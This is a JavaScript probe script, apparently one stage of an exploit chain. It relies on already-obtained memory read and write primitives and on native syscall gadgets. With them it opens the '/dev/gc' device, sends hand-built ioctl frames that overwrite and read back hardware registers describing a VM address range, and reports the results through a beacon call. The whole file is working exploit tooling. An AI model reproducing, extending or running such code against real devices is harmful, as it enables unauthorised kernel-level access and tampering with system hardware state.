// probe359 — verify the default-page write and read the vmid VA range.
// R1 write 0x296c=0x64de0; R2/R3 read it back (did it stick?)
// R4..R11 read 0x290b/0x290c (START lo/hi) and 0x292b/0x292c (END lo/hi)
// R12 restore 0x296c
const FRAME = 0xc0488131, READ = 0x40108129, CLOSE = 0xc0088133;
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let w = -2, def = 0, sLo = 0, sHi = 0, eLo = 0, eHi = 0, err = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function regwrite(reg, value) {
  zero(F);
  write32(F + 0x30, 0xc0021000);
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0x80000000);
  write32(F + 0x3c, 0x00000000);
  write32(F + 0x04, 0xc0033700);
  write32(F + 0x08, 0x00100000);
  write32(F + 0x0c, reg);
  write32(F + 0x10, 0x00000000);
  write32(F + 0x14, value);
  write32(F + 0x18, 0x00000000);
  write32(F + 0x1c, 0x00000000);
}
function copyreg(reg) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00000000);
  write32(F + 0x10, reg);
  write32(F + 0x14, 0x00000000);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.POC_ROUNDS = 13;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(x) { const s = native_context.stage.backing; return BigInt(stage_view.getUint32(x - s, true)) | (BigInt(stage_view.getUint32(x - s + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  const reads = [[2, 0x296c], [4, 0x290b], [6, 0x290c], [8, 0x292b], [10, 0x292c]];
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) { regwrite(0x296c, 0x00064de0); return [FR('wdef'), CL('c1'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  for (const [rr, reg] of reads) {
    if (R === rr) { copyreg(reg); return [FR('c' + reg.toString(16)), CL('c' + rr), { address: t.errno_fn, args: [], tag: 'errno' }]; }
    if (R === rr + 1) return [RD('r' + reg.toString(16)), { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  regwrite(0x296c, 0x00064ddc);
  return [FR('restore'), CL('c12'), { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const val = () => Number((u64(ro) >> 8n) & 0xffffffffn);
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) { w = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 3) { def = val(); return false; }
  if (R === 5) { sLo = val(); return false; }
  if (R === 7) { sHi = val(); return false; }
  if (R === 9) { eLo = val(); return false; }
  if (R === 11) { eHi = val(); return false; }
  if (R === 12) { try { err = read_uint32(read_memory(Number(BigInt.asIntN(64, v[v.length - 1])), 4, 'e'), 0); } catch (x) { err = -3; } return true; }
  return false;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P359', `fd=${fd}|w=${w}|def=${h(def)}|start=${h(sHi)}${h(sLo)}|end=${h(eHi)}${h(eLo)}|e${err}`);
}
